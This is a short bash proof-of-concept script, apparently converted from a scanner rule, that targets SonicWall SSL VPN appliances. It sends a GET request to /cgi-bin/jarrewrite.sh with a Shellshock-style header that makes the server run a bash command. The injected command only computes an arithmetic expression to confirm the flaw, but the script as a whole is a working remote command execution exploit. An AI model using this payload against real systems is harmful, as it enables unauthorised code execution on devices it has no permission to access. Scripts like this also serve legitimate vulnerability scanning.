#!/bin/bash
# Converted from pocs\sonicwall-ssl-vpn-rce.yml

r1=$(( $RANDOM % (44800 - 40000) + 40000 ))
r2=$(( $RANDOM % (1144800 - 1140000) + 1140000 ))

echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/cgi-bin/jarrewrite.sh" "X-Test:() { :; }; echo ; /bin/bash -c 'expr $r1 - $r2'"
